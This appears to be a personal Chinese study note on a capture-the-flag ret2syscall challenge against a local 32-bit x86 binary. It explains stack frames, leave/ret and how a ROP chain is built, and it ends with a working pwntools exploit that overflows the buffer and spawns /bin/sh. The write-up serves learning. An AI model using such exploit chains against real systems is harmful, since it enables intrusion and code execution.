
- [[#这里介绍一个小技术：用ROPgadget来找字符串，比其他方法好用多了：|这里介绍一个小技术：用ROPgadget来找字符串，比其他方法好用多了：]]
- [[#啊，我发现，我还是对栈结构很不熟悉，所以这里科普一下|啊，我发现，我还是对栈结构很不熟悉，所以这里科普一下]]
	- [[#啊，我发现，我还是对栈结构很不熟悉，所以这里科普一下#真的很重要，push ebp这些的命令，其实不是真的指针真的寄存器，而是寄存器的值|真的很重要，push ebp这些的命令，其实不是真的指针真的寄存器，而是寄存器的值]]
- [[#这里还要再阐释一下栈帧和原始栈空间|这里还要再阐释一下栈帧和原始栈空间]]
- [[#这里有一个我一直以来无法理解的一个很大的误区。|这里有一个我一直以来无法理解的一个很大的误区。]]
	- [[#这里有一个我一直以来无法理解的一个很大的误区。#我去太牛了，之前一直没明白，现在才发现整个过程多么的巧妙。不过要注意ebp和esp是不在栈里面的，不要搞混了，这一搞混，好多地方都理解不过来。|我去太牛了，之前一直没明白，现在才发现整个过程多么的巧妙。不过要注意ebp和esp是不在栈里面的，不要搞混了，这一搞混，好多地方都理解不过来。]]
- [[#值得注意的是，这里全是针对x86 32进制的软件来研究的|值得注意的是，这里全是针对x86 32进制的软件来研究的]]


# 自己看了书上的概念后，在不看答案的情况下，先自己尝试：

- 首先呢，可以看到的是，这是一个Linux的x86可执行文件，然后先逆向一下：

![Pasted image 20260117132856.png](<../pictures/Pasted image 20260117132856.png>)

可以看到，是一个很正常的gets函数的一个main函数，vulnfunc函数中是典型的 栈溢出 漏洞

---
好，理论成立，开始实践：
**先checksec一下，只有NX保护**
先gadget一下system函数和 /bin/sh 参数
可以发现，完全没有system函数的存在，但是有 /bin/sh 参数

## 这里介绍一个小技术：用ROPgadget来找字符串，比其他方法好用多了：

```shell
ROPgadget --binary ./pwn --string "/bin/sh"
```

## 啊，我发现，我还是对栈结构很不熟悉，所以这里科普一下

[[Pwn-栈结构-了解科普]]

### 真的很重要，push ebp这些的命令，其实不是真的指针真的寄存器，而是寄存器的值



我们在本题中，在gets函数这里，其实是从数组的地址这里开始覆盖到ebp的

![Pasted image 20260117144917.png](<../pictures/Pasted image 20260117144917.png>)

## 这里还要再阐释一下栈帧和原始栈空间
![Pasted image 20260117145321.png](<../pictures/Pasted image 20260117145321.png>)

也就是说，原本我的ebp就这么一个寄存器，存着调用者的栈基址，然后先用push ebp把调用者的ebp入栈，以便调用后恢复调用者的栈帧，然后再mov ebp，esp，把ebp指针的值修改到栈顶，接着再sub esp，0x28（降低esp），开辟函数运行的栈空间。

![Pasted image 20260117145905.png](<../pictures/Pasted image 20260117145905.png>)

然后函数调用完后的leave和ret指令大概是这么个回事：
先调用leave，leave也就是mov esp，ebp；pop ebp，将esp修改为ebp的值，也就是把函数的栈帧清空销毁，然后再弹出栈顶的值给ebp，而这里的栈顶存放的则是原来的ebp的地址。
再调用ret，也就是pop eip，将原来保存的main_next弹给eip，接着就继续执行原函数的代码了。

## 这里有一个我一直以来无法理解的一个很大的误区。

> [!ERROR]
> 就是ebp或者esp这些只是寄存器，它们并不在栈上，所以当我还在疑惑leave的流程时，就对pop ebp很疑惑，心想栈顶不应该是esp吗，然后各种纠结，这么一解释就全通了。


然后我们大概需要这么一个栈的结构：

```
[被调用函数的栈帧]

\\栈基址

int_0x80   (软件中断指令，用于触发系统调用)

edx
ecx      (用于执行execve的三个参数)
ebx

pop edx;pop ecx;pop ebx;ret    (将execve的参数弹到对应的寄存器上以供execve函数使用)
(注：这里的ret是用来 衔接 ROP链的，将栈顶的int_0x80弹到eip上用于执行系统调用)

eax

pop eax;ret
(注：这里的ret是用来将pop edx ecx...这条gadget放到eip来执行的)

*栈溢出覆盖数据

\\栈顶
```

**当函数结束后，** 会调用leave，先mov esp,ebp，将esp设置为ebp的值（这时候其实esp也是溢出后覆盖的0x000000了），然后pop ebp，将栈顶的值弹给ebp。这时候由于原来的栈顶，也就是原本应该正常弹给ebp的正常的返回地址在payload中被修改为诸如 “junk”这些的垃圾值了，所以，后面在执行ret的时候，会将栈顶的 pop eax；ret弹给 eip 执行， 然后一步步通过ret串联起了整个ROP链

### 我去太牛了，之前一直没明白，现在才发现整个过程多么的巧妙。不过要注意ebp和esp是不在栈里面的，不要搞混了，这一搞混，好多地方都理解不过来。

# 值得注意的是，这里全是针对x86 32进制的软件来研究的




给出exp：
```python
from pwn import *

context(arch='i386', os='linux')

p = process('./ret2syscall')
# gdb.attach(p, "b *0x080488E9")

binsh = 0x080ea068

pop_eax_ret = 0x080b8526
pop_edx_ecx_ebx_ret = 0x0806f200

int_0x80 = 0x0806ce55

payload = b"A" * 0x108 + b"junk" + p32(pop_eax_ret) + p32(11) + p32(pop_edx_ecx_ebx_ret) + p32(0) \
+ p32(0) + p32(binsh) + p32(int_0x80)

p.sendlineafter(b'ret2syscall\n', payload)

p.interactive()

```
